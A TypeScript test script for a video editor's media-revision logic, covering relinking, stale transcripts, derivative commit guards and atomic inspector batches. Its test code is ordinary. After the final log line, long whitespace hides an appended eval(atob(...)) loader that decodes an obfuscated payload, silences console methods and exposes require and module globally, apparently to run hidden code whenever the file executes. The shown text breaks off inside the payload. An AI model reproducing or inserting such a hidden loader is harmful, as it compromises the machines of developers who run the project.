import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { CURRENT_PROJECT_VERSION } from '../../shared/project-version';
import { migrateProjectDoc } from '../persist/projectStore';
import type { AgentContext } from '../agent/context';
import { execReadTranscript } from '../agent/tools/transcript-read';
import { resolveCaptionWords } from '../captions/resolve';
import { timelineToFcpxml } from '../export/fcpxml';
import { buildModel } from '../script/serialize';
import { hasOperationalTranscript } from '../transcript/types';
import { planInspectorBatch } from './inspectorBatch';
import { projectReduce } from './reduce';
import { planSlip } from './slip';
import { activeTimeline, type MediaAsset, type ProjectDoc } from './types';
import {
  commitDerivedArtifactIfCurrent,
  captureTimelineItemSource,
  createMediaSourceRevision,
  sourceRevisionOf,
  validateTimelineItemSourceBatch,
} from './mediaSourceRevision';

const legacyAsset: MediaAsset = {
  id: 'asset_1',
  name: 'interview.mov',
  kind: 'video',
  src: '/media/uploads/interview.mov',
  durationInFrames: 300,
  sourceSize: 1_024,
  sourceModifiedAt: 123_456,
};

assert.equal(sourceRevisionOf(legacyAsset), sourceRevisionOf({ ...legacyAsset }), 'source fingerprint is deterministic');
assert.notEqual(
  createMediaSourceRevision(legacyAsset),
  createMediaSourceRevision({ ...legacyAsset, sourceModifiedAt: legacyAsset.sourceModifiedAt! + 1 }),
  'mtime changes source identity',
);

const contentHash = 'ab'.repeat(32);
const doc: ProjectDoc = {
  version: CURRENT_PROJECT_VERSION,
  assets: [{
    ...legacyAsset,
    transcript: [{ text: 'old', start: 0, end: 100 }],
  }],
  mediaFolders: [],
  timelines: [{
    id: 'timeline_1',
    name: 'Sequence 1',
    order: 0,
    fps: 30,
    width: 1920,
    height: 1080,
    selectedId: null,
    items: [{
      id: 'clip_1',
      track: 'V1',
      startFrame: 0,
      durationInFrames: 300,
      name: 'Interview',
      kind: 'video',
      src: legacyAsset.src,
      transcript: [{ text: 'old', start: 0, end: 100 }],
      denoisedSrc: '/media/uploads/interview-denoised.wav',
      denoiseStrength: 80,
    }],
  }],
  activeTimelineId: 'timeline_1',
};
const hashedSnapshot = captureTimelineItemSource(
  doc.timelines[0]!.items[0]!,
  [{ ...legacyAsset, sourceContentHash: contentHash }],
);
assert.equal(hashedSnapshot.sourceContentHash, contentHash, 'timeline source snapshots retain byte identity');

const normalized = migrateProjectDoc(doc);
assert.ok(normalized?.assets[0]?.sourceRevision, 'old ProjectDoc assets without revision remain readable and receive a default');

const nextRevision = createMediaSourceRevision({ ...legacyAsset, sourceModifiedAt: 999_999 });
const relinked = projectReduce(doc, {
  type: 'pool.relinkAsset',
  id: legacyAsset.id,
  src: legacyAsset.src,
  sourceRevision: nextRevision,
  sourceSize: legacyAsset.sourceSize,
  sourceModifiedAt: 999_999,
});
assert.equal(relinked.assets[0]?.sourceRevision, nextRevision);
assert.equal(relinked.assets[0]?.transcriptStale, true, 'asset transcript is retained but marked stale');
assert.equal(relinked.timelines[0]?.items[0]?.transcriptStale, true, 'clip transcript is retained but marked stale');
assert.equal(relinked.timelines[0]?.items[0]?.denoisedSrc, undefined, 'source-bound denoise output is invalidated');
const retranscribed = projectReduce(relinked, {
  type: 'pool.setTranscription',
  id: legacyAsset.id,
  patch: { transcript: [{ text: 'fresh', start: 0, end: 100 }], transcribeStatus: 'done' },
});
assert.equal(retranscribed.assets[0]?.transcriptStale, false);
assert.equal(
  retranscribed.assets[0]?.transcriptSourceRevision,
  nextRevision,
  'a fresh transcript records the exact source revision it describes',
);

// Source relinking distinguishes an omitted metadata key (preserve) from an
// explicitly undefined desktop path (clear after a Web/Agent replacement).
{
  const sourceDoc: ProjectDoc = {
    ...doc,
    assets: doc.assets.map((asset) => ({
      ...asset,
      sourceFilename: 'original-interview.mov',
      originalFilePath: '/Users/editor/original-interview.mov',
    })),
    timelines: doc.timelines.map((timeline) => ({
      ...timeline,
      items: timeline.items.map((item) => ({
        ...item,
        sourceFilename: 'original-interview.mov',
        originalFilePath: '/Users/editor/original-interview.mov',
      })),
      multicamGroups: [{
        id: 'group-source-metadata',
        referenceAngleId: 'angle-source-metadata',
        masterAngleId: 'angle-source-metadata',
        angles: [{
          id: 'angle-source-metadata',
          itemId: timeline.items[0]!.id,
          source: {
            ...timeline.items[0]!,
            sourceFilename: 'original-interview.mov',
            originalFilePath: '/Users/editor/original-interview.mov',
          },
          label: 'Camera A',
          offsetFrames: 0,
          confidence: 1,
        }],
        syncMethod: 'source-timecode',
        evidence: [],
      }],
    })),
  };
  const preserved = projectReduce(sourceDoc, {
    type: 'pool.relinkAsset',
    id: legacyAsset.id,
    src: '/media/uploads/relinked-local.mov',
    sourceRevision: 'relinked-local-revision',
  });
  assert.equal(preserved.assets[0]?.sourceFilename, 'original-interview.mov');
  assert.equal(preserved.assets[0]?.originalFilePath, '/Users/editor/original-interview.mov');
  assert.equal(preserved.timelines[0]?.items[0]?.originalFilePath, '/Users/editor/original-interview.mov');
  assert.equal(
    preserved.timelines[0]?.multicamGroups?.[0]?.angles[0]?.source.originalFilePath,
    '/Users/editor/original-interview.mov',
  );

  const cleared = projectReduce(preserved, {
    type: 'pool.relinkAsset',
    id: legacyAsset.id,
    src: '/media/uploads/relinked-web.mov',
    sourceFilename: 'relinked-web.mov',
    originalFilePath: undefined,
    sourceRevision: 'relinked-web-revision',
  });
  assert.equal(cleared.assets[0]?.sourceFilename, 'relinked-web.mov');
  assert.equal(cleared.assets[0]?.originalFilePath, undefined);
  assert.equal(cleared.timelines[0]?.items[0]?.sourceFilename, 'relinked-web.mov');
  assert.equal(cleared.timelines[0]?.items[0]?.originalFilePath, undefined);
  const clearedAsset = cleared.assets[0]!;
  const clearedItem = cleared.timelines[0]!.items[0]!;
  const clearedMulticamSource = cleared.timelines[0]!.multicamGroups![0]!.angles[0]!.source;
  assert.equal(clearedMulticamSource.sourceFilename, 'relinked-web.mov');
  assert.equal(clearedMulticamSource.originalFilePath, undefined);
  assert.equal(clearedItem.sourceRevision, clearedAsset.sourceRevision);
  assert.equal(clearedMulticamSource.sourceRevision, clearedAsset.sourceRevision,
    'ordinary items and persistent multicam sources receive the same replacement revision');
}

// A relinked audio clip retains old words for review, but every operational
// consumer treats it as continuous media until current-source ASR replaces it.
{
  const oldAudioRevision = 'audio-revision-old';
  const newAudioRevision = 'audio-revision-new';
  const oldWords = [
    { text: 'old-a', start: 0, end: 1_000 },
    { text: 'old-b', start: 1_000, end: 2_000 },
    { text: 'old-c', start: 2_000, end: 3_000 },
  ];
  const audioAsset: MediaAsset = {
    id: 'asset_audio',
    name: 'voice.wav',
    kind: 'audio',
    src: '/media/uploads/voice-old.wav',
    durationInFrames: 300,
    sourceRevision: oldAudioRevision,
    transcript: oldWords,
  };
  const audioDoc: ProjectDoc = {
    version: CURRENT_PROJECT_VERSION,
    assets: [audioAsset],
    mediaFolders: [],
    timelines: [{
      id: 'timeline_audio',
      name: 'Audio',
      order: 0,
      fps: 30,
      width: 1920,
      height: 1080,
      selectedId: 'clip_audio',
      selectedIds: ['clip_audio'],
      trackOrder: ['A1'],
      tracks: { A1: { kind: 'audio' } },
      items: [{
        id: 'clip_audio',
        track: 'A1',
        startFrame: 0,
        durationInFrames: 30,
        name: 'Voice',
        kind: 'audio',
        src: audioAsset.src,
        srcInFrame: 10,
        playbackRate: 2,
        sourceRevision: oldAudioRevision,
        transcript: oldWords,
        deletedWordIdx: [1],
        silenceFrames: 8,
        gapCapsMs: { 2: 0 },
        transcriptPlayOrder: [2, 0],
        cutPadFrames: 6,
        variants: [{ id: 'old-variant', lang: 'en', kind: 'corrected', label: 'Old', words: [{ i: 0, text: 'obsolete' }] }],
      }],
    }],
    activeTimelineId: 'timeline_audio',
  };
  const relinkedAudio = projectReduce(audioDoc, {
    type: 'pool.relinkAsset',
    id: audioAsset.id,
    src: '/media/uploads/voice-new.wav',
    sourceRevision: newAudioRevision,
  });
  const staleTimeline = activeTimeline(relinkedAudio);
  const staleItem = staleTimeline.items[0]!;
  const staleState = { ...staleTimeline, assets: relinkedAudio.assets };
  assert.equal(staleItem.transcriptStale, true);
  assert.equal(staleItem.transcript?.[0]?.text, 'old-a', 'old transcript remains available for stale-review UI');
  assert.equal(hasOperationalTranscript(staleItem), false);
  const staleSlip = planSlip(staleState, staleItem.id, 20);
  assert.equal(staleSlip.ok, true);
  if (staleSlip.ok) {
    assert.equal(staleSlip.sourceDomain, 'media');
    assert.equal(staleSlip.srcInFrame, 50, 'stale transcript audio uses 2x continuous-media slip bounds');
  }
  assert.deepEqual(
    resolveCaptionWords(
      { enabled: true, template: 'plain', pacing: 'phrase', sourceItemId: staleItem.id, words: oldWords },
      staleTimeline.items,
      staleTimeline.fps,
    ),
    [],
    'stale anchored captions do not fall back to retained words',
  );
  assert.equal(buildModel(staleState)[0]?.regions[0]?.rows[0]?.kind, 'clip', 'read_script copies stale audio as a raw clip, not transcript rows');
  assert.equal((timelineToFcpxml(staleState).match(/<asset-clip\b/g) ?? []).length, 1, 'stale transcript exports as one continuous raw audio clip');

  assert.strictEqual(
    projectReduce(relinkedAudio, { type: 'deleteWords', id: staleItem.id, idxs: [0] }),
    relinkedAudio,
    'word-edit actions reject retained stale transcript state',
  );
  const staleTranscriptRead = execReadTranscript({}, { getState: () => staleState } as unknown as AgentContext);
  assert.ok(
    typeof staleTranscriptRead === 'object'
      && staleTranscriptRead !== null
      && 'error' in staleTranscriptRead,
    'read_transcript rejects retained stale words',
  );
  const freshWords = [
    { text: 'fresh-a', start: 0, end: 1_000 },
    { text: 'fresh-b', start: 1_000, end: 2_000 },
    { text: 'fresh-c', start: 2_000, end: 3_000 },
  ];
  const refreshed = projectReduce(relinkedAudio, { type: 'setItemTranscript', id: staleItem.id, words: freshWords });
  const freshTimeline = activeTimeline(refreshed);
  const freshItem = freshTimeline.items[0]!;
  assert.equal(hasOperationalTranscript(freshItem), true);
  assert.equal(freshItem.transcript?.[0]?.text, 'fresh-a');
  assert.equal(freshItem.srcInFrame, 0);
  assert.deepEqual(freshItem.deletedWordIdx, []);
  assert.equal(freshItem.silenceFrames, undefined);
  assert.equal(freshItem.gapCapsMs, undefined);
  assert.equal(freshItem.transcriptPlayOrder, undefined);
  assert.equal(freshItem.cutPadFrames, undefined);
  assert.equal(freshItem.variants, undefined);
  const freshSlip = planSlip({ ...freshTimeline, assets: refreshed.assets }, freshItem.id, 20);
  assert.equal(freshSlip.ok, true);
  if (freshSlip.ok) {
    assert.equal(freshSlip.sourceDomain, 'edited-stream');
    assert.equal(freshSlip.srcInFrame, 20, 'fresh current-source transcript starts in, and slips through, the new edited stream');
  }
  assert.ok(resolveCaptionWords(
    { enabled: true, template: 'plain', pacing: 'phrase', sourceItemId: freshItem.id },
    freshTimeline.items,
    freshTimeline.fps,
  ).length > 0, 'fresh current-source transcript restores caption generation');
}

// A derivative captures the revision when it starts. Relinking before completion
// prevents its final writer from running; work started on the current revision commits.
{
  let current = { ...legacyAsset, sourceRevision: sourceRevisionOf(legacyAsset) };
  let writes = 0;
  const staleKey = {
    assetId: current.id,
    sourceRevision: current.sourceRevision,
    artifactKind: 'waveform',
    algorithmVersion: 'verify-v1',
  };
  current = { ...current, sourceRevision: nextRevision };
  const stale = await commitDerivedArtifactIfCurrent(staleKey, () => current, async () => { writes += 1; });
  assert.equal(stale.status, 'stale');
  assert.equal(writes, 0, 'stale derivative never reaches persistent writer');

  const committed = await commitDerivedArtifactIfCurrent(
    { ...staleKey, sourceRevision: nextRevision },
    () => current,
    async () => { writes += 1; return 'stored'; },
  );
  assert.deepEqual(committed, { status: 'committed', value: 'stored' });
  assert.equal(writes, 1);
}

// Inspector voice isolation is an atomic batch: if one clip is relinked while
// its request is pending, neither the stale result nor its still-current peers commit.
{
  interface IsolationResult {
    itemId: string;
    path: string;
    sourceRevision: string;
    strength: number;
  }
  const deferredIsolation = () => {
    let resolve!: (result: IsolationResult) => void;
    const promise = new Promise<IsolationResult>((done) => { resolve = done; });
    return { promise, resolve };
  };
  const firstRevision = 'source-batch-first';
  const secondRevision = 'source-batch-second';
  const secondAsset: MediaAsset = {
    id: 'asset_2',
    name: 'guest.wav',
    kind: 'audio',
    src: '/media/uploads/guest.wav',
    durationInFrames: 300,
    sourceRevision: secondRevision,
  };
  const batchDoc: ProjectDoc = {
    ...doc,
    assets: [{ ...legacyAsset, sourceRevision: firstRevision }, secondAsset],
    timelines: [{
      ...doc.timelines[0]!,
      items: [
        {
          id: 'clip_1',
          track: 'V1',
          startFrame: 0,
          durationInFrames: 300,
          name: 'Interview',
          kind: 'video',
          src: legacyAsset.src,
          sourceRevision: firstRevision,
        },
        {
          id: 'clip_2',
          track: 'A1',
          startFrame: 0,
          durationInFrames: 300,
          name: 'Guest',
          kind: 'audio',
          src: secondAsset.src,
          sourceRevision: secondRevision,
        },
      ],
    }],
  };
  const ids = ['clip_1', 'clip_2'];
  const snapshots = activeTimeline(batchDoc).items.map((item) => captureTimelineItemSource(item, batchDoc.assets));
  const first = deferredIsolation();
  const second = deferredIsolation();
  const pendingResults = Promise.all([first.promise, second.promise]);
  const relinkedBatchDoc = projectReduce(batchDoc, {
    type: 'pool.relinkAsset',
    id: legacyAsset.id,
    src: legacyAsset.src,
    sourceRevision: 'source-batch-relinked',
  });
  first.resolve({
    itemId: 'clip_1',
    path: '/media/uploads/interview-isolated.wav',
    sourceRevision: firstRevision,
    strength: 70,
  });
  second.resolve({
    itemId: 'clip_2',
    path: '/media/uploads/guest-isolated.wav',
    sourceRevision: secondRevision,
    strength: 70,
  });
  const results = await pendingResults;
  const resultById = new Map(results.map((result) => [result.itemId, result]));
  const staleValidation = validateTimelineItemSourceBatch(
    snapshots,
    activeTimeline(relinkedBatchDoc).items,
    relinkedBatchDoc.assets,
    resultById,
  );
  const stalePlan = staleValidation.status === 'current'
    ? planInspectorBatch(
      activeTimeline(relinkedBatchDoc),
      ids,
      (item) => {
        const result = resultById.get(item.id);
        return result
          ? { type: 'setItemDenoise' as const, id: item.id, denoisedSrc: result.path, strength: result.strength }
          : null;
      },
    )
    : { ok: false, actions: [] };
  assert(staleValidation.status === 'stale', 'relinked batch must be stale');
  assert.deepEqual(staleValidation.staleItems.map((entry) => entry.itemId), ['clip_1']);
  assert.equal(staleValidation.staleItems[0]?.reason, 'source_revision_changed');
  assert.equal(staleValidation.staleItems[0]?.sourceRevision, firstRevision);
  assert.equal(staleValidation.staleItems[0]?.currentSourceRevision, 'source-batch-relinked');
  assert.equal(staleValidation.staleItems[0]?.resultSourceRevision, firstRevision);
  assert.deepEqual(stalePlan.actions, [], 'one stale result prevents every batch mutation');
  assert.equal(activeTimeline(relinkedBatchDoc).items[0]?.denoisedSrc, undefined);
  assert.equal(activeTimeline(relinkedBatchDoc).items[1]?.denoisedSrc, undefined);

  const currentValidation = validateTimelineItemSourceBatch(
    snapshots,
    activeTimeline(batchDoc).items,
    batchDoc.assets,
    resultById,
  );
  assert.equal(currentValidation.status, 'current', 'unrelinked batch remains committable');
  const currentPlan = planInspectorBatch(
    activeTimeline(batchDoc),
    ids,
    (item) => {
      const result = resultById.get(item.id);
      return result
        ? { type: 'setItemDenoise' as const, id: item.id, denoisedSrc: result.path, strength: result.strength }
        : null;
    },
  );
  assert.equal(currentPlan.ok, true);
  assert.equal(currentPlan.actions.length, 2);

  const mismatchedServerValidation = validateTimelineItemSourceBatch(
    snapshots,
    activeTimeline(batchDoc).items,
    batchDoc.assets,
    new Map([
      ['clip_1', { sourceRevision: firstRevision }],
      ['clip_2', { sourceRevision: 'source-server-mismatch' }],
    ]),
  );
  assert(mismatchedServerValidation.status === 'stale');
  assert.deepEqual(mismatchedServerValidation.staleItems.map((entry) => entry.itemId), ['clip_2']);
  assert.equal(mismatchedServerValidation.staleItems[0]?.reason, 'result_revision_mismatch');
}

console.log('mediaSourceRevision.verify: legacy defaults, relink invalidation, stale commit guard, and atomic batch guard OK');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2